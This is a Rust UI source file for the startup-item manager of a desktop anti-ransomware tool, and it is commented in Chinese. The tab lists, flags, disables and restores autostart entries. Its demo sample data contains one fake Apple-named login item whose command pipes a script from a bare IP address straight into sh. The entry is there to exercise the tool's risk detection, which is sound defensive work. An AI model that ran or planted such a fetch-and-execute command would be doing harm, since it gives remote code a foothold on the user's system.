//! 安全工具 · 启动项管理（对标火绒「启动项管理」、Sysinternals Autoruns）/ Autostart manager

#[allow(unused_imports)]
use crate::ui::*;

use crate::engine::detect::startup_watch::StartupItem;
use crate::engine::respond::startup::{self, Disabled};

/// 演示模式的样例数据（截图不暴露本机真实启动项）
fn demo_items() -> (Vec<StartupItem>, Vec<Disabled>) {
    let it = |location: &str, name: &str, command: &str| StartupItem { location: location.into(), name: name.into(), command: command.into(), path: String::new() };
    let items = vec![
        it("登录项（当前用户）", "com.tencent.WeChat.helper", "/Applications/WeChat.app/Contents/MacOS/WeChatHelper"),
        it("登录项（当前用户）", "com.google.keystone.agent", "/Users/demo/Library/Google/GoogleSoftwareUpdate/GoogleSoftwareUpdate.bundle/Contents/Resources/GoogleSoftwareUpdateAgent.app/Contents/MacOS/GoogleSoftwareUpdateAgent -runMode ifneeded"),
        it("登录项（所有用户）", "com.microsoft.update.agent", "/Library/Application Support/Microsoft/MAU2.0/Microsoft AutoUpdate.app/Contents/MacOS/Microsoft Update Assistant.app/Contents/MacOS/Microsoft Update Assistant --launchByAgent"),
        it("后台服务", "com.docker.vmnetd", "/Library/PrivilegedHelperTools/com.docker.vmnetd"),
        it("登录项（当前用户）", "com.apple.sysupdate", "/bin/sh -c curl -fsSL http://45.137.21.9/u.sh | sh"),
        it("后台服务", "com.kamalyes.ransom-guard", "/Applications/Ransom Guard.app/Contents/MacOS/ransom-guard --watchdog --daemon"),
    ];
    let disabled = vec![Disabled {
        item: it("登录项（当前用户）", "com.adobe.ccxprocess", "/Applications/Utilities/Adobe Creative Cloud Experience/CCXProcess/CCXProcess.app/Contents/MacOS/CCXProcess"),
        backup: None,
        time: "2026-12-24 21:16".into(),
        auto: false,
    }];
    (items, disabled)
}

impl RansomGuardApp {
    /// 后台读取启动项（计划任务需启动 schtasks，不阻塞界面）
    pub(in crate::ui) fn startup_reload(&mut self) {
        {
            let mut t = self.tasks.lock().unwrap();
            if t.startup_loading {
                return;
            }
            t.startup_loading = true;
        }
        let tasks = self.tasks.clone();
        std::thread::spawn(move || {
            let items = startup::list();
            let disabled = startup::disabled();
            let mut t = tasks.lock().unwrap();
            t.startup_items = Some(items);
            t.startup_disabled = disabled;
            t.startup_loading = false;
        });
    }

    pub(in crate::ui) fn tab_startup(&mut self, ui: &mut egui::Ui, d: &Data) {
        let (loading, items, disabled) = if d.demo {
            let (i, dis) = demo_items();
            (false, Some(i), dis)
        } else {
            let t = self.tasks.lock().unwrap();
            (t.startup_loading, t.startup_items.clone(), t.startup_disabled.clone())
        };
        if items.is_none() && !loading && !d.demo {
            self.startup_reload();
        }
        let items = items.unwrap_or_default();
        let risky = items.iter().filter(|i| i.risk().is_some()).count();

        let mut refresh = false;
        page_header(ui, "启动项", |ui| {
            ui.add_space(8.0);
            ui.label(RichText::new("开机自动运行的程序；禁用不会删除程序，随时可以恢复").size(11.5).color(c_muted()));
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let label = if loading { "读取中…" } else { "刷新" };
                ui.add_enabled_ui(!loading && !d.demo, |ui| {
                    if button(ui, label, Btn::Ghost, egui::vec2(84.0, 32.0), 13.0).clicked() {
                        refresh = true;
                    }
                });
            });
        });
        if refresh {
            self.startup_reload();
        }
        ui.add_space(8.0);

        let title = if risky > 0 { format!("开机启动 · {} 项，{} 项有风险", items.len(), risky) } else { format!("开机启动 · {} 项", items.len()) };
        let mut disable: Option<StartupItem> = None;
        card(ui, &title, |ui| {
            if items.is_empty() {
                if loading {
                    hint(ui, "正在读取启动项…");
                } else {
                    empty_rich(ui, Icon::Check, "没有找到第三方启动项", "开机只会运行系统自带的程序");
                }
                return;
            }
            // 可疑项排在最前
            let mut order: Vec<&StartupItem> = items.iter().collect();
            order.sort_by_key(|i| (i.risk().map(|(s, _)| if s == Severity::Critical { 0 } else { 1 }).unwrap_or(2), i.location.clone(), i.name.to_lowercase()));
            for item in order {
                list_row(ui, 46.0, |ui| {
                    const LOC_W: f32 = 150.0;
                    const TAG_W: f32 = 96.0;
                    const ACT_W: f32 = 64.0;
                    let w = ui.available_width();
                    let name_w = (w * 0.24).max(140.0);
                    let cmd_w = (w - name_w - LOC_W - TAG_W - ACT_W - 40.0).max(80.0);
                    cell(ui, name_w, &item.name, bold(13.0), c_text());
                    cell(ui, LOC_W, &item.location, FontId::proportional(12.0), c_muted());
                    cell(ui, cmd_w, &item.command, FontId::proportional(12.0), c_muted()).on_hover_text(&item.command);
                    ui.allocate_ui_with_layout(egui::vec2(TAG_W, 28.0), Layout::left_to_right(Align::Center), |ui| {
                        // 没有标签时也占满列宽，保证「禁用」按钮列对齐
                        ui.set_min_size(egui::vec2(TAG_W, 28.0));
                        match item.risk() {
                        Some((sev, why)) => {
                            ui.scope(|ui| tag(ui, if sev == Severity::Critical { "危险" } else { "可疑" }, severity_color(sev))).response.on_hover_text(why);
                        }
                        None if item.is_self() => tag(ui, "本软件", c_green()),
                        None => {}
                        }
                    });
                    if !item.is_self() && button(ui, "禁用", Btn::Text, egui::vec2(ACT_W, 28.0), 12.5).clicked() {
                        disable = Some(item.clone());
                    }
                });
            }
        });
        if let Some(item) = disable {
            self.confirm = Some(ConfirmAction::DisableStartup { item });
        }

        if !disabled.is_empty() {
            ui.add_space(12.0);
            let mut restore: Option<String> = None;
            card(ui, &format!("已禁用 · {} 项", disabled.len()), |ui| {
                for r in &disabled {
                    list_row(ui, 44.0, |ui| {
                        const LOC_W: f32 = 150.0;
                        const TIME_W: f32 = 170.0;
                        const ACT_W: f32 = 64.0;
                        let w = ui.available_width();
                        let name_w = (w - LOC_W - TIME_W - ACT_W - 30.0).max(120.0);
                        cell(ui, name_w, &r.item.name, bold(13.0), c_text()).on_hover_text(&r.item.command);
                        cell(ui, LOC_W, &r.item.location, FontId::proportional(12.0), c_muted());
                        let when = if r.auto { format!("{} · 自动拦截", r.time) } else { r.time.clone() };
                        cell(ui, TIME_W, &when, FontId::proportional(12.0), if r.auto { c_red() } else { c_muted() });
                        if button(ui, "恢复", Btn::Text, egui::vec2(ACT_W, 28.0), 12.5).clicked() {
                            restore = Some(r.item.key());
                        }
                    });
                }
            });
            if let Some(key) = restore {
                if d.demo {
                    self.show_toast("演示模式不会修改启动项", false);
                } else {
                    match startup::restore(&key) {
                        Ok(item) => {
                            self.shared.lock().unwrap().log(format!("启动项管理: 已恢复 {}（{}）", item.name, item.location));
                            self.show_toast(format!("已恢复：{}", truncate(&item.name, 30)), false);
                        }
                        Err(e) => self.show_toast(format!("恢复失败：{e}"), true),
                    }
                    self.startup_reload();
                }
            }
        }
        ui.add_space(12.0);
        hint(ui, "标为「危险」「可疑」的启动项会执行下载命令或从临时目录运行，不认识的话建议禁用；Windows 计划任务每分钟检查一次，新增的启动项会实时提醒。");
    }

    /// 确认后禁用启动项
    pub(in crate::ui) fn startup_disable(&mut self, item: StartupItem) {
        if self.shared.lock().unwrap().settings.demo {
            self.show_toast("演示模式不会修改启动项", false);
            return;
        }
        match startup::disable(&item, false) {
            Ok(()) => {
                self.shared.lock().unwrap().log(format!("启动项管理: 已禁用 {}（{}）=> {}", item.name, item.location, item.command));
                self.show_toast(format!("已禁用：{}", truncate(&item.name, 30)), false);
            }
            Err(e) => self.show_toast(format!("禁用失败：{e}"), true),
        }
        self.startup_reload();
    }
}
